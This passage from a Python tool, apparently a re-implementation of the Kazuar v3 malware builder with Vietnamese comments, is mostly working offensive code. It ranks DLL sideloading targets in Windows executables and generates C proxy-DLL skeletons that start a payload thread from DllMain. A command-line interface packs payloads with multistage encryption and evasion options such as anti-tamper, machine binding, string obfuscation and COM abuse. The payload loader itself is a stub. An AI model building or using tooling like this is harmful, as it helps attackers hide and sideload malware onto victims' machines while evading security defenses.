    "wldap32.dll", "wow64cpu.dll", "ws2_32.dll",
}

COMMONLY_HIJACKED = {
    "version.dll", "winmm.dll", "dbghelp.dll",
    "dwmapi.dll", "cryptsp.dll", "cryptbase.dll",
    "profapi.dll", "sspicli.dll", "wintrust.dll",
    "userenv.dll", "mpr.dll", "msimg32.dll",
}


def analyze_pe_imports(filepath: str) -> dict:
    """
    Parse PE file (EXE hoac DLL) de tim DLL dependencies.
    Minimal PE parser — chi doc imports, khong can thu vien ngoai.
    """
    with open(filepath, "rb") as f:
        data = f.read()

    if data[:2] != b"MZ":
        raise ValueError("Not a valid PE file (missing MZ header)")

    pe_offset = struct.unpack_from("<I", data, 0x3C)[0]
    if data[pe_offset:pe_offset+4] != b"PE\x00\x00":
        raise ValueError("Not a valid PE file (missing PE signature)")

    machine = struct.unpack_from("<H", data, pe_offset + 4)[0]
    is_64bit = machine == 0x8664
    characteristics = struct.unpack_from("<H", data, pe_offset + 22)[0]
    is_dll = bool(characteristics & 0x2000)

    # Optional header
    opt_offset = pe_offset + 24
    opt_magic = struct.unpack_from("<H", data, opt_offset)[0]

    if opt_magic == 0x20b:  # PE32+
        import_rva = struct.unpack_from("<I", data, opt_offset + 120)[0]
        num_rva = struct.unpack_from("<I", data, opt_offset + 108)[0]
        sec_size = struct.unpack_from("<I", data, opt_offset + 148)[0] if num_rva > 4 else 0
        sections_offset = opt_offset + 240
    else:  # PE32
        import_rva = struct.unpack_from("<I", data, opt_offset + 104)[0]
        num_rva = struct.unpack_from("<I", data, opt_offset + 92)[0]
        sec_size = struct.unpack_from("<I", data, opt_offset + 132)[0] if num_rva > 4 else 0
        sections_offset = opt_offset + 224

    # Parse sections
    num_sections = struct.unpack_from("<H", data, pe_offset + 6)[0]
    sections = []
    for i in range(num_sections):
        s_off = sections_offset + i * 40
        s_vaddr = struct.unpack_from("<I", data, s_off + 12)[0]
        s_vsize = struct.unpack_from("<I", data, s_off + 8)[0]
        s_rawptr = struct.unpack_from("<I", data, s_off + 20)[0]
        sections.append((s_vaddr, s_vsize, s_rawptr))

    def rva_to_offset(rva):
        for s_vaddr, s_vsize, s_rawptr in sections:
            if s_vaddr <= rva < s_vaddr + s_vsize:
                return rva - s_vaddr + s_rawptr
        return None

    # Parse imports
    imports = []
    import_details = {}
    if import_rva > 0:
        imp_offset = rva_to_offset(import_rva)
        if imp_offset:
            idx = 0
            while True:
                entry_off = imp_offset + idx * 20
                if entry_off + 20 > len(data):
                    break
                name_rva = struct.unpack_from("<I", data, entry_off + 12)[0]
                if name_rva == 0:
                    break
                name_offset = rva_to_offset(name_rva)
                if name_offset and name_offset < len(data):
                    end = data.index(b"\x00", name_offset)
                    dll_name = data[name_offset:end].decode("ascii", errors="replace")
                    imports.append(dll_name)

                    # Parse function names
                    ilt_rva = struct.unpack_from("<I", data, entry_off)[0]
                    functions = []
                    if ilt_rva > 0:
                        ilt_off = rva_to_offset(ilt_rva)
                        if ilt_off:
                            f_idx = 0
                            entry_size = 8 if is_64bit else 4
                            while True:
                                f_off = ilt_off + f_idx * entry_size
                                if f_off + entry_size > len(data):
                                    break
                                thunk = struct.unpack_from(
                                    "<Q" if is_64bit else "<I", data, f_off)[0]
                                if thunk == 0:
                                    break
                                ordinal_flag = 1 << (63 if is_64bit else 31)
                                if thunk & ordinal_flag:
                                    functions.append(f"Ordinal_{thunk & 0xFFFF}")
                                else:
                                    hint_off = rva_to_offset(thunk & 0x7FFFFFFF)
                                    if hint_off and hint_off + 2 < len(data):
                                        try:
                                            fname_end = data.index(b"\x00", hint_off + 2)
                                            functions.append(data[hint_off+2:fname_end].decode(
                                                "ascii", errors="replace"))
                                        except (ValueError, UnicodeDecodeError):
                                            pass
                                f_idx += 1
                    import_details[dll_name] = functions
                idx += 1

    return {
        "filename": os.path.basename(filepath),
        "is_exe": not is_dll,
        "is_64bit": is_64bit,
        "is_signed": sec_size > 0,
        "imports": imports,
        "import_details": import_details,
    }


def analyze_hijack_candidates(pe_info: dict) -> list[dict]:
    """Phan tich PE imports de tim DLL co the hijack."""
    candidates = []
    for dll_name in pe_info["imports"]:
        dll_lower = dll_name.lower()
        is_known = dll_lower in KNOWN_DLLS
        is_common = dll_lower in COMMONLY_HIJACKED
        functions = pe_info["import_details"].get(dll_name, [])

        if is_known:
            risk = "none"
            note = "KnownDLL — KHONG the hijack"
        elif is_common:
            risk = "high"
            note = "Thuong bi hijack trong thuc te"
        elif dll_lower.startswith("api-ms-") or dll_lower.startswith("ext-ms-"):
            risk = "low"
            note = "API Set — kho hijack"
        else:
            risk = "medium"
            note = "Co the hijack neu DLL khong trong System32"

        candidates.append({
            "dll": dll_name,
            "risk": risk,
            "is_known_dll": is_known,
            "functions_count": len(functions),
            "functions": functions[:10],
            "note": note,
        })
    return candidates


def print_hijack_analysis(filepath: str) -> None:
    """Phan tich va in ket qua DLL hijack cho 1 PE file."""
    pe_info = analyze_pe_imports(filepath)
    candidates = analyze_hijack_candidates(pe_info)

    print(f"\n  DLL HIJACK ANALYSIS: {pe_info['filename']}")
    print(f"  {'='*50}")
    print(f"  Type:   {'EXE' if pe_info['is_exe'] else 'DLL'}")
    print(f"  Arch:   {'x64' if pe_info['is_64bit'] else 'x86'}")
    print(f"  Signed: {'Yes' if pe_info['is_signed'] else 'No'}")
    print(f"  Imports: {len(pe_info['imports'])} DLLs")

    high = [c for c in candidates if c["risk"] == "high"]
    medium = [c for c in candidates if c["risk"] == "medium"]

    if high:
        print(f"\n  --- HIGH RISK (nen thu truoc) ---")
        for c in high:
            print(f"  [{c['dll']}] {c['functions_count']} functions — {c['note']}")
    if medium:
        print(f"\n  --- MEDIUM RISK ---")
        for c in medium:
            print(f"  [{c['dll']}] {c['functions_count']} functions — {c['note']}")

    print(f"\n  --- So sanh voi Kazuar v3 ---")
    print(f"  Kazuar: HP FutureSmart + hpbprndiLOC.dll (vendor co chu ky)")
    print(f"  EXE nay: {pe_info['filename']} — ", end="")
    if pe_info["is_signed"]:
        print("co chu ky -> phu hop cho DLL sideloading")
    else:
        print("khong co chu ky -> can can nhac")

    return candidates


def generate_proxy_skeleton(dll_name: str, functions: list[str],
                            output_path: str) -> None:
    """
    Tao C skeleton cho proxy DLL.
    Proxy forward tat ca calls sang DLL goc + chay payload khi DllMain.
    """
    dll_base = os.path.splitext(dll_name)[0]

    lines = [
        f"// Proxy DLL skeleton for {dll_name}",
        f"// Generated by Kazuar v3 Builder",
        "",
        "#include <windows.h>",
        "",
        f"static HMODULE hOrigDll = NULL;",
        "",
    ]

    for func in functions:
        if func.startswith("Ordinal_"):
            lines.append(f'#pragma comment(linker, "/export:{func}='
                         f'{dll_base}_orig.{func},NONAME")')
        else:
            lines.append(f'#pragma comment(linker, "/export:{func}='
                         f'{dll_base}_orig.{func}")')

    lines.extend([
        "",
        "static void ExecutePayload(void) {",
        "    // TODO: Decrypt + load stage tiep theo",
        "    // 1. Doc encrypted payload tu resource hoac file",
        "    // 2. XOR decrypt (native_xor_three_key)",
        "    // 3. AES-256-CBC decrypt",
        "    // 4. Inflate (decompress)",
        "    // 5. Load .NET assembly vao memory",
        "}",
        "",
        "BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {",
        "    if (reason == DLL_PROCESS_ATTACH) {",
        "        DisableThreadLibraryCalls(hModule);",
        f'        hOrigDll = LoadLibraryA("{dll_base}_orig.dll");',
        "        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)ExecutePayload,",
        "                     NULL, 0, NULL);",
        "    } else if (reason == DLL_PROCESS_DETACH) {",
        "        if (hOrigDll) FreeLibrary(hOrigDll);",
        "    }",
        "    return TRUE;",
        "}",
    ])

    with open(output_path, "w") as f:
        f.write("\n".join(lines))
    print(f"  [+] Proxy skeleton: {output_path}")
    print(f"      Functions forwarded: {len(functions)}")
    print(f"      Rename: {dll_name} -> {dll_base}_orig.dll")


# ============================================================================
# PHAN 9: CLI (mo rong voi subcommands cho POC features)
# ============================================================================

def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 Builder — Educational Re-implementation (Yeu cau 2)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Vi du:
  # Encrypt/decrypt payload (giong Kazuar v3):
  python kazuar_builder.py build -i payload.bin -o packed.bin --seed "2337973361"
  python kazuar_builder.py build -i payload.bin -o packed.bin --evasion enable
  python kazuar_builder.py build -i packed.bin -o unpacked.bin -m decrypt --seed "2337973361"

  # Encrypt nhieu stage voi random key (gop y POC #1):
  python kazuar_builder.py multistage -i s0.bin s1.bin s2.bin -o encrypted/
  python kazuar_builder.py multistage -i s0.bin s1.bin s2.bin -o encrypted/ --chain
  python kazuar_builder.py multistage -i encrypted/ -o decrypted/ -m decrypt

  # Phan tich DLL hijack cho EXE (gop y POC #3):
  python kazuar_builder.py hijack -i target.exe
  python kazuar_builder.py hijack -i original.dll --proxy proxy.c

  # Xem bao cao flow + evasion:
  python kazuar_builder.py report"""
    )

    sub = parser.add_subparsers(dest="command")

    # --- Subcommand: build (mac dinh, tuong thich nguoc) ---
    build_cmd = sub.add_parser("build", help="Encrypt/decrypt payload voi evasion flags")
    build_cmd.add_argument("-i", "--input", required=True)
    build_cmd.add_argument("-o", "--output", required=True)
    build_cmd.add_argument("-s", "--seed", default="2337973361")
    build_cmd.add_argument("-m", "--mode", choices=["encrypt", "decrypt"], default="encrypt")
    build_cmd.add_argument("--evasion", choices=["enable", "disable"])
    build_cmd.add_argument("--xor-obfuscation", choices=["enable", "disable"], default="disable")
    build_cmd.add_argument("--anti-tamper", choices=["enable", "disable"], default="disable")
    build_cmd.add_argument("--machine-binding", choices=["enable", "disable"], default="disable")
    build_cmd.add_argument("--string-obfuscation", choices=["enable", "disable"], default="disable")
    build_cmd.add_argument("--native-xor", choices=["enable", "disable"], default="disable")
    build_cmd.add_argument("--dll-sideloading", choices=["enable", "disable"], default="disable")
    build_cmd.add_argument("--com-abuse", choices=["enable", "disable"], default="disable")
    build_cmd.add_argument("--thread-execution", choices=["enable", "disable"], default="disable")
    build_cmd.add_argument("--hijack-dll", default="version.dll",
                           help="DLL target cho sideloading (default: version.dll)")
    build_cmd.add_argument("--deploy-path", default=None,
                           help="Deploy path cho COM abuse script")
    build_cmd.add_argument("--entry-class", default="KazuarPayload.Loader",
                           help="Entry class cho thread execution")
    build_cmd.add_argument("--entry-method", default="Execute",
                           help="Entry method cho thread execution")

    # --- Subcommand: multistage (gop y POC #1 & #2) ---
    ms_cmd = sub.add_parser("multistage",
                            help="Encrypt/decrypt nhieu stage voi random key")
    ms_cmd.add_argument("-i", "--input", nargs="+", required=True,
                        help="Cac file stage (encrypt) hoac thu muc (decrypt)")
    ms_cmd.add_argument("-o", "--output", required=True, help="Thu muc output")
    ms_cmd.add_argument("-m", "--mode", choices=["encrypt", "decrypt"], default="encrypt")
    ms_cmd.add_argument("--chain", action="store_true",
                        help="Encrypt theo chuoi (key stage N+1 nam trong stage N)")

    # --- Subcommand: hijack (gop y POC #3) ---
    hj_cmd = sub.add_parser("hijack",
                            help="Phan tich DLL hijack cho EXE")
    hj_cmd.add_argument("-i", "--input", required=True, help="PE file (EXE hoac DLL)")
    hj_cmd.add_argument("--proxy", help="Tao proxy DLL skeleton (output C file)")

    # --- Subcommand: report ---
    sub.add_parser("report", help="Bao cao flow Kazuar v3 + evasion analysis")

    args = parser.parse_args()

    # Tuong thich nguoc: neu khong co subcommand, check --report hoac -i/-o
    if args.command is None:
        # Check neu co --report trong sys.argv
        if "--report" in sys.argv:
            print_report()
            return
        # Check neu co -i va -o (cu phap cu)
        if "-i" in sys.argv and "-o" in sys.argv:
            # Re-parse voi build subcommand
            sys.argv.insert(1, "build")
            args = parser.parse_args()
        else:
            parser.print_help()
            return

    if args.command == "report":
        print_report()

    elif args.command == "build":
        _handle_build(args)

    elif args.command == "multistage":
        _handle_multistage(args)

    elif args.command == "hijack":
        _handle_hijack(args)


def _handle_build(args):
    """Xu ly subcommand build."""
    xor_obf = args.xor_obfuscation == "enable"
    anti_tamp = args.anti_tamper == "enable"
    machine_bind = args.machine_binding == "enable"
    string_obf = args.string_obfuscation == "enable"
    native_xor = args.native_xor == "enable"
    dll_sideload = args.dll_sideloading == "enable"
    com_abuse = args.com_abuse == "enable"
    thread_exec = args.thread_execution == "enable"

    if args.evasion:
        flag = args.evasion == "enable"
        xor_obf = anti_tamp = machine_bind = flag
        string_obf = native_xor = flag
        dll_sideload = com_abuse = thread_exec = flag

    if not os.path.isfile(args.input):
        print(f"[!] Khong tim thay: {args.input}")
        sys.exit(1)

    with open(args.input, "rb") as f:
        input_data = f.read()

    print(f"[*] Mode: {args.mode}")
    print(f"[*] Input: {args.input} ({len(input_data)} bytes)")
    print(f"[*] Seed: \"{args.seed}\"")
    print(f"[*] Evasion flags:")
    for name, val in [("xor_obfuscation", xor_obf), ("anti_tamper", anti_tamp),
                      ("machine_binding", machine_bind), ("string_obfuscation", string_obf),
                      ("native_xor", native_xor), ("dll_sideloading", dll_sideload),
                      ("com_abuse", com_abuse), ("thread_execution", thread_exec)]:
        print(f"      {name:24s} {'ON' if val else 'OFF'}")
    print()

    if args.mode == "encrypt":
        output_dir = os.path.dirname(os.path.abspath(args.output)) or "."
        output_data, generated_files = build_payload(
            input_data, args.seed,
            output_dir=output_dir,
            xor_obfuscation=xor_obf, anti_tamper=anti_tamp,
            machine_binding=machine_bind, string_obfuscation=string_obf,
            native_xor=native_xor, dll_sideloading=dll_sideload,
            com_abuse=com_abuse, thread_execution=thread_exec,
            hijack_dll=args.hijack_dll,
            deploy_path=args.deploy_path,
            entry_class=args.entry_class,
            entry_method=args.entry_method,
        )

        with open(args.output, "wb") as f:
            f.write(output_data)

        ratio = len(output_data) / len(input_data) * 100 if input_data else 0
        print(f"\n[+] Encrypted: {len(input_data)} -> {len(output_data)} bytes ({ratio:.1f}%)")
        print(f"[+] Saved: {args.output}")
        if generated_files:
            print(f"\n[+] Generated artifacts:")
            for gf in generated_files:
                print(f"      {gf}")
    else:
        output_data = extract_payload(input_data, args.seed, machine_binding=machine_bind)
        with open(args.output, "wb") as f:
            f.write(output_data)
        print(f"\n[+] Decrypted: {len(input_data)} -> {len(output_data)} bytes")
        print(f"[+] Saved: {args.output}")


def _handle_multistage(args):
    """Xu ly subcommand multistage."""
    if args.mode == "encrypt":
        for f in args.input:
            if not os.path.isfile(f):
                print(f"[!] Khong tim thay: {f}")
                sys.exit(1)

        print(f"[*] Multi-stage encrypt: {len(args.input)} stages")
        print(f"[*] Mode: {'chained' if args.chain else 'independent'}")
        print()

        if args.chain:
            build_multistage_chained(args.input, args.output)
        else:
            build_multistage_independent(args.input, args.output)
    else:
        input_dir = args.input[0]
        if not os.path.isdir(input_dir):
            print(f"[!] Khong tim thay thu muc: {input_dir}")
            sys.exit(1)
        print(f"[*] Multi-stage decrypt: {input_dir}")
        print()
        extract_multistage(input_dir, args.output)


def _handle_hijack(args):
    """Xu ly subcommand hijack."""
    if not os.path.isfile(args.input):
        print(f"[!] Khong tim thay: {args.input}")
        sys.exit(1)

    if args.proxy:
        # Tao proxy skeleton tu DLL
        pe_info = analyze_pe_imports(args.input)
        exports = []
        # Lay exports tu import details (neu la DLL)
        for dll, funcs in pe_info["import_details"].items():
            exports.extend(funcs)
        if not exports:
            print(f"[!] Khong tim thay functions de proxy")
            print(f"[*] Thu analyze EXE truoc: python kazuar_builder.py hijack -i target.exe")
            sys.exit(1)
        generate_proxy_skeleton(os.path.basename(args.input), exports, args.proxy)
    else:
        # Phan tich DLL hijack candidates
        print(f"[*] Analyzing: {args.input}")
        print_hijack_analysis(args.input)


if __name__ == "__main__":
    main()
